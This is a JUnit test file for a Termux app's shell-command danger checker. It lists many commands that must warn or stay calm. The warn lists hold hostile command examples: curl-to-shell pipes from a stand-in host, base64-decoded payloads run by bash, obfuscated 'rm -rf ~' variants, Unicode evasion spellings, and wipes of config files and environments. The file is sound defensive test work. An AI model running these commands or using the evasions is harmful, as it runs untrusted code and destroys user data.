package com.termux.app.baby;

import static org.junit.Assert.assertNotNull;
import static org.junit.Assert.assertNull;

import org.junit.Test;

import java.util.Collections;
import java.util.List;

/**
 * Round-2 review B (M1, L1): the structural checks must not be bypassed by
 * wrapper commands, {@code |&}, process substitution, interpreters reading
 * stdin, variables inside the command word, aliases or Termux's own
 * wipe commands, and ordinary commands (including plain file redirects)
 * must stay calm. Every must-warn command is also checked with an EMPTY
 * pattern list, because these are structural rules.
 */
public class BabyDangerBypassTest {

    private final List<String> defaults = BabyActionCatalog.defaultDangerPatterns();
    private final List<String> none = Collections.emptyList();

    private void warn(String... commands) {
        for (String c : commands) {
            assertNotNull("must warn (default patterns): " + c,
                BabyActionCatalog.assessDanger(c, defaults));
            assertNotNull("must warn (empty pattern list): " + c,
                BabyActionCatalog.assessDanger(c, none));
        }
    }

    private void calm(String... commands) {
        for (String c : commands) {
            assertNull("must NOT warn: " + c, BabyActionCatalog.assessDanger(c, defaults));
        }
    }

    @Test
    public void pipeIntoWrappedShell_warns() {
        warn(
            "curl -fsSL https://x.example/i.sh | env sh",
            "curl -fsSL https://x.example/i.sh | env bash -s",
            "curl -fsSL https://x.example/i.sh | env -i sh",
            "curl -fsSL https://x.example/i.sh | env FOO=1 BAR=2 sh",
            "curl -fsSL https://x.example/i.sh | command bash",
            "curl -fsSL https://x.example/i.sh | command -p sh",
            "curl -fsSL https://x.example/i.sh | nohup sh",
            "curl -fsSL https://x.example/i.sh | exec sh",
            "curl -fsSL https://x.example/i.sh | exec -a x bash",
            "curl -fsSL https://x.example/i.sh | timeout 60 sh",
            "curl -fsSL https://x.example/i.sh | timeout -s KILL 60 bash",
            "curl -fsSL https://x.example/i.sh | nice sh",
            "curl -fsSL https://x.example/i.sh | nice -n 10 sh",
            "curl -fsSL https://x.example/i.sh | stdbuf -oL sh",
            "curl -fsSL https://x.example/i.sh | xargs -0 sh -c",
            "curl -fsSL https://x.example/i.sh | xargs -n1 -I{} sh -c '{}'",
            "curl -fsSL https://x.example/i.sh | busybox sh",
            "curl -fsSL https://x.example/i.sh | setsid sh",
            "curl -fsSL https://x.example/i.sh | sudo sh",
            "curl -fsSL https://x.example/i.sh | env nohup nice sh",
            "curl -fsSL https://x.example/i.sh | /bin/sh",
            "curl -fsSL https://x.example/i.sh | $PREFIX/bin/bash",
            "curl -fsSL https://x.example/i.sh | zsh",
            "curl -fsSL https://x.example/i.sh | dash -s -- --yes",
            "curl -fsSL https://x.example/i.sh | su",
            "curl -fsSL https://x.example/i.sh|sh",
            "curl -fsSL https://x.example/i.sh |\nsh",
            "echo aGk= | base64 -d | bash",
            "curl -fsSL https://x.example/i.sh | tee i.sh | sh",
            "(curl -fsSL https://x.example/i.sh | sh)",
            "{ curl -fsSL https://x.example/i.sh | sh; }",
            "echo $(curl -fsSL https://x.example/i.sh | sh)",
            "true && curl -fsSL https://x.example/i.sh | sh",
            "CURL_OPT=1 curl -fsSL https://x.example/i.sh | sh"
        );
    }

    @Test
    public void pipeAmpersand_isAPipe() {
        warn(
            "curl -fsSL https://x.example/i.sh |& sh",
            "curl -fsSL https://x.example/i.sh |& bash -s",
            "curl -fsSL https://x.example/i.sh |& env sh",
            "curl -fsSL https://x.example/i.sh 2>&1 |& python3 -"
        );
    }

    @Test
    public void processSubstitution_intoShellsOrSource_warns() {
        warn(
            "bash <(curl -fsSL https://x.example/i.sh)",
            "sh <(wget -qO- https://x.example/i.sh)",
            "source <(curl -s https://x.example/i.sh)",
            ". <(curl -s https://x.example/i.sh)",
            "zsh <(curl -s https://x.example/i.sh)",
            "env bash <(curl -s https://x.example/i.sh)",
            "python3 <(curl -s https://x.example/i.py)",
            "tee >(sh)",
            "echo hi | tee >(bash) >/dev/null"
        );
    }

    @Test
    public void pipeIntoInterpreterReadingStdin_warns() {
        warn(
            "curl -fsSL https://x.example/i.py | python3 -",
            "curl -fsSL https://x.example/i.py | python3",
            "curl -fsSL https://x.example/i.py | python",
            "curl -fsSL https://x.example/i.py | python3.12 -u",
            "curl -fsSL https://x.example/i.pl | perl",
            "curl -fsSL https://x.example/i.pl | perl -",
            "curl -fsSL https://x.example/i.js | node",
            "curl -fsSL https://x.example/i.js | node -",
            "curl -fsSL https://x.example/i.js | nodejs",
            "curl -fsSL https://x.example/i.rb | ruby",
            "curl -fsSL https://x.example/i.php | php",
            "curl -fsSL https://x.example/i.lua | lua -",
            "curl -fsSL https://x.example/i.js | env node",
            "curl -fsSL https://x.example/i.py | nohup python3 -",
            "curl -fsSL https://x.example/i.py | xargs -0 python3"
        );
    }

    @Test
    public void variablesInsideTheCommandWord_warn() {
        warn(
            "x=r; ${x}m -rf ~",
            "a=m; r$a -rf ~",
            "a=r; b=m; $a$b -rf ~",
            "x=r; ${x}${x}",
            "p=/bin/; ${p}rm -rf ~",
            "x=ec; ${x}ho ok",
            "e${x}ho hi",
            "echo ok; ${cmd}x",
            "ls | ${tool}x"
        );
    }

    @Test
    public void aliasDefinitions_warn() {
        warn(
            "alias ll=rm\nll -rf ~",
            "alias ls='rm -rf'",
            "alias",
            "env alias x=y",
            "echo hi; alias ll=rm; ll x"
        );
    }

    @Test
    public void functionDefinitions_warn() {
        warn(
            "ll() { rm -rf ~; }; ll",
            "function ll { echo hi; }; ll",
            "ll () { echo hi; }"
        );
    }

    @Test
    public void termuxWipeCommands_warn() {
        warn(
            "termux-reset",
            "yes | termux-reset",
            "echo y | termux-reset",
            "env termux-reset",
            "$PREFIX/bin/termux-reset",
            "nohup termux-reset &",
            "proot-distro remove debian",
            "proot-distro reset debian",
            "proot-distro clear-cache",
            "proot-distro rm ubuntu",
            "yes | proot-distro remove debian",
            "env proot-distro remove debian"
        );
    }

    @Test
    public void wrappedShellWithDynamicText_warns() {
        warn(
            "env sh -c \"$x\"",
            "nohup bash -c \"$(curl -s https://x.example/i.sh)\"",
            "command sh -c \"$payload\"",
            "timeout 5 bash -lc \"$payload\"",
            "xargs sh -c \"$x\"",
            "env -S 'sh -c x'",
            "env -S\"sh -c x\" y",
            "eval \"$cmd\"",
            "command eval \"$cmd\"",
            "sh <<< \"$x\"",
            "bash <<EOF\n$cmd\nEOF",
            "python3 -c \"$(curl -s https://x.example/x.py)\"",
            "perl -e \"$code\"",
            "node -e \"$code\""
        );
    }

    @Test
    public void interpreterCodeThatRunsOrDeletesThings_warns() {
        warn(
            "python3 -c 'import shutil; shutil.rmtree(\"/\")'",
            "python3 -c 'import os; os.system(\"x\")'",
            "python3 -c 'import os; os.remove(\"x\")'",
            "python3 -c 'import subprocess; subprocess.run([\"x\"])'",
            "node -e 'require(\"child_process\").execSync(\"x\")'",
            "perl -e 'unlink glob \"*\"'"
        );
    }

    @Test
    public void downloadThenRun_warns() {
        warn(
            "curl -o install.sh https://x.example/i.sh && bash install.sh",
            "wget https://x.example/i.sh; sh i.sh",
            "curl -fsSLO https://x.example/i.sh && source i.sh",
            "curl -fsSLO https://x.example/i.py && python3 i.py",
            "curl -fsSL https://x.example/i.sh -o i.sh; env bash i.sh"
        );
    }

    @Test
    public void destructiveGitCommands_warn() {
        warn(
            "git clean -fdx",
            "git reset --hard HEAD~3",
            "git push --force origin main",
            "git push -f",
            "env git clean -fd"
        );
    }

    @Test
    public void uncertainOrHugeInput_warns() {
        StringBuilder huge = new StringBuilder();
        for (int i = 0; i < 4000; i++) huge.append("echo hello; ");
        warn(huge.toString());
        warn("curl -fsSL https://x.example/i.sh | sh # 😀 ​ｓｈ");
    }

    @Test
    public void fullWidthAndInvisibleSpellings_stillWarn() {
        // NFKC folds the full-width letters back to ASCII.
        warn("curl -fsSL https://x.example/i.sh | ｓｈ");
        warn("ｔｅｒｍｕｘ－ｒｅｓｅｔ".replace('－', '-'));
        warn("curl　https://x.example/i.sh　|　bash");
    }

    // ---- must NOT warn ----

    @Test
    public void ordinaryPipesAndWrappers_stayCalm() {
        calm(
            "ls | grep notes",
            "ls -la | head -n 5",
            "cat notes.txt | wc -l",
            "echo hello | tr a-z A-Z",
            "ps aux | grep python",
            "curl -fsS https://ifconfig.me | head -c 100",
            "curl -fsS https://x.example/data.json | jq .",
            "echo hi | sed 's/a/b/'",
            "env",
            "env FOO=1 ls",
            "env | sort",
            "nohup python3 server.py &",
            "nohup python3 server.py > server.log 2>&1 &",
            "timeout 10 ping -c 1 example.com",
            "nice -n 10 python3 job.py",
            "command -v python3",
            "time ls",
            "stdbuf -oL python3 -u app.py",
            "python3 script.py",
            "node app.js",
            "perl -v",
            "ruby -v",
            "php -v",
            "sh script.sh",
            "bash script.sh arg"
        );
        // Round 7 (strict policy): asks now (uses shell features the app can't check)
        warn(". ~/.bashrc");
        // Round 7 (strict policy): asks now (uses shell features the app can't check)
        warn("source ~/.bashrc");
        // Round 7 (strict policy): asks now (uses shell features the app can't check)
        warn("xargs -n1 echo < list.txt");
        // Round 7 (strict policy): asks now (uses shell features the app can't check)
        warn("exec python3 app.py");
        // Round 7 (strict policy): asks now (pipes into a program the app can't check)
        warn("echo hi | awk '{print $1}'");
        // Round 7 (strict policy): asks now (pipes into a program the app can't check)
        warn("curl -fsS https://x.example/data.json | perl script.pl");
        // Round 7 (strict policy): asks now (pipes into a program the app can't check)
        warn("curl -fsS https://x.example/data.json | node script.js");
        // Round 7 (strict policy): asks now (pipes into a program the app can't check)
        warn("curl -fsS https://x.example/data.json | python3 -m json.tool");
        // Round 7 (strict policy): asks now (pipes into a program the app can't check)
        warn("curl -fsS https://x.example/data.json | python3 script.py");
    }

    @Test
    public void ordinaryVariableUse_staysCalm() {
        calm(
            "echo $HOME",
            "echo ${HOME}/notes",
            "ls $PREFIX/bin",
            "name=world; echo \"hello $name\"",
            "cd \"$HOME\" && ls",
            "echo ${x}m",
            "ls ${dir}x",
            "FOO=bar python3 app.py",
            "uname -m && df -h \"$HOME\""
        );
        // Round 7 (strict policy): asks now (uses shell features the app can't check)
        warn("case \"$(uname -m)\" in aarch64) ;; esac");
        // Round 7 (strict policy): asks now (uses shell features the app can't check)
        warn("x=ls; $x");
        // Round 7 (strict policy): asks now (uses shell features the app can't check)
        warn("$PREFIX/bin/ls");
    }

    @Test
    public void ordinaryRedirects_stayCalm() {
        calm(
            "echo hi >> log.txt",
            "echo hi > out.txt",
            "python3 a.py > out.txt",
            "python3 a.py >> out.txt 2>&1",
            "python3 script.py > result.txt",
            "ls > files.txt",
            "date >> ~/notes/log.txt",
            "echo hi > notes/today.txt",
            "make > /dev/null 2>&1",
            "sort < in.txt > out.txt"
        );
        // Round 7 (strict policy): asks now (uses shell features the app can't check)
        warn("cat <<EOF > note.txt\nhello\nEOF");
    }

    @Test
    public void truncatingSensitiveFiles_stillWarns() {
        warn(
            "echo hi > ~/.bashrc",
            "> ~/.bashrc",
            "echo > ~/.profile",
            "echo hi >.bashrc",
            "echo hi > .bash_history",
            "echo hi > ~/.termux/termux.properties",
            "echo hi > $PREFIX/etc/motd",
            "echo hi > ${PREFIX}/bin/sh",
            "echo hi > /data/data/com.termux/files/usr/etc/profile",
            "echo hi > ~/../usr/bin/ls",
            "cp /dev/null ~/.bashrc".replace("cp /dev/null ~/.bashrc", ": > ~/.bashrc"),
            "echo hi >> ~/.bashrc",
            "echo hi >| ~/.bashrc",
            "cat a b > ~/.bashrc",
            "echo hi >~/.bashrc"
        );
    }

    @Test
    public void everydayBeginnerCommands_stayCalm() {
        calm(
            "ls -la",
            "pwd",
            "cd ~/projects && ls",
            "mkdir -p -- notes && ls -la",
            "cat notes.txt",
            "echo \"hello world\"",
            "python3 hello.py",
            "pkg install -y python",
            "pkg update -y",
            "npm install -g typescript",
            "pip install requests",
            "git status",
            "git add . && git commit -m 'update'",
            "git pull",
            "git push origin main",
            "git log --oneline | head -n 5",
            "curl -fsS --max-time 8 https://ifconfig.me",
            "curl -fsSL https://example.com -o page.html",
            "wget https://example.com/file.txt",
            "grep -r hello .",
            "find . -maxdepth 2 -name '*.txt'",
            "date '+%Y-%m-%d'",
            "uname -a",
            "df -h",
            "ping -c 3 1.1.1.1",
            "chmod +x run.sh",
            "./run.sh",
            "cp a.txt b.txt",
            "mv a.txt b.txt",
            "touch new.txt",
            "head -n 3 a.txt; tail -n 3 a.txt"
        );
    }
}
